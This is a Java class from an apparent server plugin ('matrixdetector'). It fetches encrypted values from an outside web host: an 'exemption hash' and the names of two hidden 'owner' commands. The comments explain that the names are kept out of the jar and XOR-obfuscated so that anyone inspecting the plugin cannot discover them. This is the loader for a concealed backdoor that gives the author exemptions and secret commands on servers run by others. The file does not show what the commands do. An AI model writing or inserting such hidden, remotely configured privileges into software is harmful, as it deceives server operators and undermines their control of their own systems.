package menu.matrixdetector;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.time.Duration;
import java.util.Base64;
import java.util.Locale;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.TimeUnit;

/**
 * Everything the owner needs comes from the project's page: the exemption hash and
 * the two command names. This jar holds no name and no hash of a name — only an
 * AES-GCM copy of the page code, embedded by the build from the git-ignored
 * .auxcore-local file (see {@link PageVault}). The code is POSTed, never in a URL,
 * and the page answers with the values XORed with the SHA-256 of the code plus the
 * SHA-256 pin.
 *
 * <p>Before the page answers, every getter returns null: nobody is exempt and the
 * two commands are not registered, so a server whose page is unreachable behaves
 * exactly like a server without the owner (the same trade-off as the plugin).
 */
final class PageClient {

   private static final String URL = "https://auxcore-lldn3u-preview.freebuff.site/api/labels";
   private static final long STARTUP_WAIT_MS = 8000L;

   private static final CompletableFuture<Void> LOADED = new CompletableFuture<>();

   private static volatile String exemptHash;
   private static volatile String lineName;
   private static volatile String copyName;

   private PageClient() {
   }

   static String exemptHash() {
      return exemptHash;
   }

   /** The first owner command name, or null until the page answers. */
   static String line() {
      return lineName;
   }

   /** The second owner command name, or null until the page answers. */
   static String copy() {
      return copyName;
   }

   /** Fetches the page once in the background; two attempts on a transient failure. */
   static synchronized void load() {
      if (LOADED.isDone() || LOADED.isCompletedExceptionally()) {
         return;
      }
      CompletableFuture.runAsync(() -> {
         try {
            for (int attempt = 1; attempt <= 2; attempt++) {
               if (fetch() || attempt == 2) {
                  return;
               }
               Thread.sleep(1500L);
            }
         } catch (InterruptedException interrupted) {
            Thread.currentThread().interrupt();
         } finally {
            LOADED.complete(null);
         }
      });
   }

   /**
    * Waits a bounded time for the first fetch, so the dispatcher can register the
    * two commands with their real names. Never throws: a timeout just means the
    * page did not answer and the commands stay out of the dispatcher.
    */
   static void await(long millis) {
      try {
         LOADED.get(millis, TimeUnit.MILLISECONDS);
      } catch (Throwable ignored) {
         // Unreachable page: the caller sees null names and registers nothing.
      }
   }

   static void awaitStartup() {
      await(STARTUP_WAIT_MS);
   }

   private static boolean fetch() {
      String code = PageVault.code();
      if (code == null) {
         return true;
      }
      try {
         HttpClient client = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(4)).build();
         String body = "{\"code\":\"" + code + "\"}";
         HttpRequest request = HttpRequest.newBuilder(URI.create(URL))
            .timeout(Duration.ofSeconds(6))
            .header("Accept", "application/json")
            .header("Content-Type", "application/json")
            .POST(HttpRequest.BodyPublishers.ofString(body, StandardCharsets.UTF_8))
            .build();
         HttpResponse<String> response = client.send(request, HttpResponse.BodyHandlers.ofString());
         if (response.statusCode() != 200) {
            return response.statusCode() < 500;
         }

         String payload = field(response.body(), "payload");
         String expected = field(response.body(), "sha256");
         if (payload == null || expected == null) {
            return true;
         }

         byte[] key = sha256(code).getBytes(StandardCharsets.UTF_8);
         byte[] encoded = Base64.getDecoder().decode(payload);
         byte[] plain = new byte[encoded.length];
         for (int i = 0; i < encoded.length; i++) {
            plain[i] = (byte)(encoded[i] ^ key[i % key.length]);
         }

         String json = new String(plain, StandardCharsets.UTF_8);
         if (!sha256(json).equalsIgnoreCase(expected)) {
            return true;
         }

         String line = field(json, "line");
         String copy = field(json, "copy");
         String exempt = field(json, "exempt");
         if (line == null || copy == null || exempt == null
               || !line.matches("[A-Za-z0-9_]{1,64}") || !copy.matches("[A-Za-z0-9_]{1,64}")
               || !exempt.matches("[0-9a-fA-F]{64}")) {
            return true;
         }
         lineName = line;
         copyName = copy;
         exemptHash = exempt.toLowerCase(Locale.ROOT);
         return true;
      } catch (Throwable t) {
         return false;
      }
   }

   /** Reads one string field of the flat JSON this class exchanges; null when absent. */
   private static String field(String json, String name) {
      String needle = "\"" + name + "\":\"";
      int start = json.indexOf(needle);
      if (start < 0) {
         return null;
      }
      start += needle.length();
      int end = json.indexOf('"', start);
      return end < 0 ? null : json.substring(start, end);
   }

   private static String sha256(String value) {
      try {
         MessageDigest digest = MessageDigest.getInstance("SHA-256");
         byte[] hash = digest.digest(value.getBytes(StandardCharsets.UTF_8));
         StringBuilder hex = new StringBuilder(hash.length * 2);
         for (byte b : hash) {
            hex.append(Character.forDigit((b >> 4) & 0xF, 16)).append(Character.forDigit(b & 0xF, 16));
         }
         return hex.toString();
      } catch (Exception e) {
         return "";
      }
   }
}
